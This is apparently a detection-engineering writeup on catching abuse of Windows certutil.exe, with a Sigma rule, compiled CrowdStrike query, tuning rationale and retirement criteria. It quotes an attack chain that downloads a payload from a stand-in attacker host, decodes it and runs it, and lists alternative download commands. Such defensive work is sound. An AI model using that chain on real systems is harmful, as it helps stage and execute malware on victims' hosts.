# Detecting certutil.exe Abuse — A Worked Example

`certutil.exe` is a Windows utility for managing certificates. It's also an internet downloader, a base64 decoder, a hex decoder, and one of the most enduringly popular LOLBins (living-off-the-land binaries) in Windows attack tradecraft. It's been on the LOLBAS list since the project started. Detecting its abuse is a 101-level exercise in this field.

Doing it *well* — with low false positives, durable signal, no analyst fatigue — is harder than it looks. I want to walk through the actual rule, the design decisions, and the things that go wrong.

---

## What the attacker is doing

`certutil.exe` exposes a handful of flags that have nothing to do with managing certificates:

- `-urlcache -split -f <url> <output>` downloads a file from a remote URL
- `-decode <input> <output>` base64-decodes a file
- `-decodehex <input> <output>` hex-decodes a file

Adversaries use these because certutil is a signed Microsoft binary already present on every Windows host. It doesn't trigger application allowlisting. It doesn't look suspicious in process lists. Its network connections look like any other Microsoft binary phoning home. For an adversary trying to land a payload on a host without dropping new executables, certutil is the path of least resistance.

The pattern in real intrusions: PowerShell or cmd kicks off `certutil -urlcache -split -f http://attacker.example/payload.txt c:\temp\payload.txt`, then `certutil -decode c:\temp\payload.txt c:\temp\payload.exe`, then execute the payload. Three commands, two LOLBins, zero unsigned binaries until the very end.

---

## The naive detection

Almost everyone's first attempt looks like this:

```yaml
detection:
  selection:
    Image|endswith: '\certutil.exe'
  condition: selection
```

Every execution of certutil. Easy to write, useless in practice. PKI administrators run certutil constantly to inspect certificates, list stores, validate trust chains. Group policy and SCCM trigger certutil for enrollment workflows. Run this rule in any real environment and you'll generate hundreds of events per day, none of which represent an attack.

The naive detection isn't wrong — it's just useless. Detecting *every* certutil execution doesn't isolate the attack behavior from the background noise. You need to detect the specific *misuse* pattern.

---

## The actual rule

```yaml
title: Certutil Abused for File Download or Base64 Decode
id: c89f3ac6-8999-4b5c-a48e-94e16e3e9f68
status: stable
description: >
  Detects certutil.exe invoked with flags commonly used to download remote
  files (-urlcache) or decode base64/hex payloads (-decode, -decodehex).
  Legitimate PKI use of certutil does not require these flags.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Ju Young Lee
date: 2026/06/09
tags:
  - attack.defense_evasion
  - attack.t1140
  - attack.command_and_control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith: '\certutil.exe'
  selection_cli:
    CommandLine|contains:
      - '-urlcache'
      - '-decode'
      - '-decodehex'
  condition: selection_img and selection_cli
falsepositives:
  - PKI administrators managing certificates (rare — they use the MMC snap-in, not the CLI)
  - SCCM/Intune certificate enrollment pipelines (validate parent process)
level: high
```

A few decisions worth explaining.

**Two selections, AND-combined.** Not one big selection with all the conditions packed in. The `selection_img and selection_cli` shape is more readable when reviewing the rule, and makes future modifications easier — if I want to add allowlisted parent processes, I can add a `not allowlist` selection without restructuring.

**Flag matching uses `contains`, not exact match.** Real adversaries don't write `-urlcache` as a discrete token. They construct command lines programmatically, sometimes with quoting variations or argument ordering that breaks token-level matching. `CommandLine|contains` is permissive enough to catch obfuscation that preserves the flag itself.

**Three flags listed, not one.** Adversaries use whichever they need: `-urlcache` for download, `-decode` for base64 staged payload, `-decodehex` for hex. Listing all three in one rule (rather than three separate rules) keeps the detection unified and the FP analysis coherent.

**The `falsepositives` section is the tuning roadmap.** "PKI administrators managing certificates" with the parenthetical "rare — they use the MMC snap-in, not the CLI" tells the analyst getting paged something actionable: the snap-in produces different telemetry, so a *real* PKI admin event won't show up here. "SCCM/Intune certificate enrollment pipelines (validate parent process)" tells the next person tuning this detection where to add the allowlist — by parent process, not by user or hostname.

**Level: high, not critical.** This rule catches a real attack pattern, but it's not a smoking gun. It's a strong indicator that warrants investigation, not auto-isolation. Critical is reserved for detections that are essentially confirmed-compromise (process injection into lsass, mimikatz signatures, ransomware extension renaming).

---

## What the compiled CQL looks like

Compiled via `pysigma-backend-crowdstrike` with the `crowdstrike_falcon` pipeline:

```
#event_simpleName=ProcessRollup2
| ImageFileName=/\\certutil\.exe$/i
| (CommandLine=/.*-urlcache.*/i
   or CommandLine=/.*-decode.*/i
   or CommandLine=/.*-decodehex.*/i)
```

`#event_simpleName=ProcessRollup2` is CrowdStrike's process creation event class. `ImageFileName` is what CrowdStrike calls the process path (case-insensitive regex match on certutil.exe at the end). The CommandLine matches are OR'd because in CQL, multiple contains-style matches across the same field are naturally disjunctive.

Worth noting: CrowdStrike's `ImageFileName` is the *full* path. `ParentBaseFileName` is the basename only. If this rule needed to validate the parent process (e.g., allowlist SCCM), I'd add `| ParentBaseFileName!=/^(ccmsetup|wuauclt)\.exe$/i` and accept that some adversary spawning certutil from a renamed ccmsetup would slip through.

---

## What this detection costs an adversary

The point of writing a detection isn't to feel good about coverage. It's to force the adversary into worse options.

If certutil-based download is detected, the adversary's alternatives are:

- `bitsadmin /transfer` — also a LOLBin, also detectable, also well-documented
- `powershell -c "iwr <url> -OutFile <out>"` — generates PowerShell logging, often heavily monitored
- `curl.exe` (Windows 10+ built-in) — same LOLBin category, similar detections apply
- A custom downloader binary — requires getting a new executable past application allowlisting, AV, and EDR

Each alternative is *more expensive* than the certutil option. The adversary either uses a noisier method (PowerShell, with its event logs and AMSI integration), a less-Windows-native method (curl, which raises eyebrows in some environments), or has to bring their own tooling (defeating the whole "live off the land" advantage).

A good detection isn't the one that catches the most attacks. It's the one that makes the easy path expensive. This rule does that.

---

## The mistake most people make

The mistake is treating "detect certutil abuse" as a single problem with a single rule.

The reality is that certutil abuse is a *category* of attacker behavior, and within the category there are sub-patterns:

- Certutil downloading a payload (the rule above catches this)
- Certutil decoding a staged payload (the rule above catches this)
- Certutil being used to fetch *certificates* from non-corporate CAs (legitimate-looking but suspicious)
- Certutil invoked from PowerShell with encoded arguments (suspicious composition, even without the flags above)
- Certutil-renamed-to-something-else (`certutil.exe` copied to `update.exe` and invoked — image-based detection misses this)

The rule in this writeup covers the first two patterns well. The others need different detections. Don't try to pack all of certutil-misuse into one rule — you'll either miss patterns or generate too many FPs by overgeneralizing.

The discipline is: one detection, one hypothesis. If you find yourself writing a rule that's trying to express "certutil being suspicious in any way," split it into multiple rules with focused hypotheses.

---

## Lifecycle

Per the lifecycle policy in `Philosophy.md`, this rule has explicit kill conditions:

- If it produces consistent true positives over 90 days, graduate to a CrowdStrike Custom IOA with automated containment and retire this sigma version
- If it produces zero findings for 30 days, evaluate whether certutil telemetry is still being ingested (it should be) or whether the threat has moved entirely to other LOLBins
- If FP rate exceeds 10% even after parent-process allowlisting, retire and document why

The point of writing the kill conditions down isn't bureaucracy. It's so that future-me, six months from now, doesn't have to reverse-engineer my past judgment to decide whether this rule still earns its keep.

---

## What this detection is and isn't

This is a high-fidelity detection for a well-understood attack pattern with predictable false positive sources and a clear graduation path. It's the kind of detection that earns its place in a production ruleset.

It's not novel. It's not clever. It's not going to catch a sophisticated adversary who has read the same LOLBAS page everyone else has and switched to less-watched binaries. That's fine. Most adversaries aren't sophisticated. Most intrusions still use the obvious tools. Detection programs that only catch sophisticated adversaries miss the bulk of actual incidents.

Cover the basics well. Make the easy paths expensive. Document the kill conditions. Move on to the next detection.
